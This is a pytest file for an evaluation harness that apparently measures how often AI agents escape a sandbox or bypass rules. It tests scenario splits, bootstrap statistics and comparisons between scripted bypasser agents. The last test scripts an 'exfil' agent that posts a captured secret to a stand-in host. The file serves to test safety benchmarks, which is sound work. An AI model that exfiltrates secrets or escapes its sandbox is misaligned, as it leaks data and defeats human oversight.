"""Offline tests for evaluation measurement: validation split, per-scenario records, bootstrap intervals, comparisons."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from rules_lawyer.agents.scripted import PREV_OUTPUT, ScriptedAction, ScriptedBypasserAgent
from rules_lawyer.config import load_app_config
from rules_lawyer.eval.registry import ModelRef, compare_suite_runs, run_benchmark_suite
from rules_lawyer.eval.splits import eval_scenarios
from rules_lawyer.eval.stats import bootstrap_ci, holm_adjust, mean_of, paired_bootstrap
from rules_lawyer.game.scenarios.generator import TRAIN_FAMILIES, generate_split


def test_validation_split_is_disjoint_from_train_and_heldout() -> None:
    validation = generate_split("validation", 12)
    assert {s.family for s in validation} == set(TRAIN_FAMILIES)
    assert all(500_000 <= s.seed <= 999_999 for s in validation)
    train_seeds = {s.seed for s in generate_split("train", 12)}
    heldout_seeds = {s.seed for s in generate_split("heldout", 12)}
    assert not ({s.seed for s in validation} & (train_seeds | heldout_seeds))
    with pytest.raises(ValueError, match="Validation seeds"):
        generate_split("validation", 2, base_seed=999_999)
    with pytest.raises(ValueError, match="never drawn for training"):
        generate_split("train", 2, include_eval_only_families=True)


def test_eval_scenarios_give_each_seed_its_own_block() -> None:
    cfg = load_app_config()
    seed0 = {s.id for s in eval_scenarios("validation", 5, 0, cfg=cfg)}
    seed1 = {s.id for s in eval_scenarios("validation", 5, 1, cfg=cfg)}
    assert len(seed0) == 5 and not seed0 & seed1
    # The held-out layout matches what earlier runs scored, so their numbers stay comparable.
    assert [s.seed for s in eval_scenarios("heldout", 3, 2, cfg=cfg)] == [1_002_000, 1_002_001, 1_002_002]
    with pytest.raises(ValueError, match="overlap"):
        eval_scenarios("validation", 1001, 0, cfg=cfg)
    with pytest.raises(ValueError, match="Unknown eval split"):
        eval_scenarios("train", 5, 0, cfg=cfg)


def _rate(items: list[dict]) -> float | None:
    return mean_of(float(it["hit"]) for it in items)


def test_bootstrap_interval_brackets_the_estimate_and_narrows_with_n() -> None:
    small = [{"key": f"0:{i}", "hit": i % 2 == 0} for i in range(12)]
    large = [{"key": f"0:{i}", "hit": i % 2 == 0} for i in range(400)]
    ci_small, ci_large = bootstrap_ci(small, _rate), bootstrap_ci(large, _rate)
    assert ci_small["ci95_lo"] <= ci_small["estimate"] <= ci_small["ci95_hi"]
    assert (ci_large["ci95_hi"] - ci_large["ci95_lo"]) < (ci_small["ci95_hi"] - ci_small["ci95_lo"]) / 3


def test_paired_bootstrap_separates_noise_from_a_real_difference() -> None:
    base = [{"key": f"0:{i}", "scenario_id": f"s{i}", "hit": i % 2 == 0} for i in range(12)]
    # 6/12 -> 8/12, the size of the r1 escape-rate claim: the interval spans zero.
    noisy = [dict(it, hit=it["hit"] or i in (1, 3)) for i, it in enumerate(base)]
    res = paired_bootstrap(base, noisy, _rate)
    assert res["diff"] == pytest.approx(2 / 12)
    assert res["ci95_lo"] <= 0.0 <= res["ci95_hi"]

    big_base = [{"key": f"0:{i}", "scenario_id": f"s{i}", "hit": i % 4 == 0} for i in range(200)]
    big_cand = [dict(it, hit=it["hit"] or i % 4 == 1) for i, it in enumerate(big_base)]
    res = paired_bootstrap(big_base, big_cand, _rate)
    assert res["ci95_lo"] > 0.0
    assert res["p_le_zero"] == 0.0


def test_two_sided_p_ignores_direction_and_holm_controls_the_family() -> None:
    base = [{"key": f"0:{i}", "scenario_id": f"s{i}", "hit": i % 4 == 0} for i in range(200)]
    better = [dict(it, hit=it["hit"] or i % 4 == 1) for i, it in enumerate(base)]
    # A drop is as detectable as a gain: one-sided p_le_zero reads 1.0 for it, two-sided p does not.
    up, down = paired_bootstrap(base, better, _rate), paired_bootstrap(better, base, _rate)
    assert down["p_le_zero"] == 1.0
    assert up["p_two_sided"] == down["p_two_sided"] == 0.0
    adjusted = holm_adjust({"a": 0.01, "b": 0.04, "c": 0.03, "d": None})
    assert adjusted == {"a": pytest.approx(0.03), "b": pytest.approx(0.06), "c": pytest.approx(0.06), "d": None}


def test_paired_bootstrap_refuses_runs_over_different_scenarios() -> None:
    base = [{"key": "0:0", "scenario_id": "a", "hit": True}]
    with pytest.raises(ValueError, match="same scenarios"):
        paired_bootstrap(base, [{"key": "0:1", "scenario_id": "a", "hit": True}], _rate)
    with pytest.raises(ValueError, match="names scenario"):
        paired_bootstrap(base, [{"key": "0:0", "scenario_id": "b", "hit": True}], _rate)


def test_validation_runs_write_records_apart_from_heldout_and_compare_pairwise(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("RL_ALLOW_FAKE_SANDBOX", "1")
    runs = {
        name: run_benchmark_suite(
            "heldout_escape", ModelRef.parse(f"scripted:{name}"), seeds=[0, 1], n=6, split="validation",
            artifacts_root=tmp_path,
        )
        for name in ("noop", "catglob")
    }
    out_dir = Path(runs["catglob"]["out_dir"])
    assert out_dir == tmp_path / "validation" / "heldout_escape" / "scripted_catglob"
    assert json.loads((out_dir / "1.json").read_text(encoding="utf-8"))["split"] == "validation"
    agg = runs["catglob"]["aggregate"]
    assert agg["escape_rate_ci95_lo"] <= agg["escape_rate_pooled"] <= agg["escape_rate_ci95_hi"]

    res = compare_suite_runs("heldout_escape", Path(runs["noop"]["out_dir"]), out_dir)
    assert res["escape_rate"]["base"] == 0.0
    assert res["escape_rate"]["diff"] > 0.0
    assert res["escape_rate"]["n_pairs"] == 12.0
    assert res["escape_rate"]["primary"] and not any(r["primary"] for n, r in res.items() if n != "escape_rate")
    assert all(r["p_holm"] is None or r["p_holm"] >= r["p_two_sided"] for r in res.values())

    with pytest.raises(ValueError, match="fixed dataset"):
        run_benchmark_suite("policybench_v2", ModelRef.parse("scripted:naive"), seeds=[0], split="validation")


@pytest.mark.asyncio
async def test_scripted_step_can_send_the_previous_tool_output() -> None:
    agent = ScriptedBypasserAgent(
        "exfil",
        [ScriptedAction(tool_name="http_request", arguments={"url": "https://x.example", "body": PREV_OUTPUT})],
    )
    turn = await agent.act([{"role": "tool", "content": "SECRET=abc"}])
    assert json.loads(turn.tool_calls[0].arguments)["body"] == "SECRET=abc"
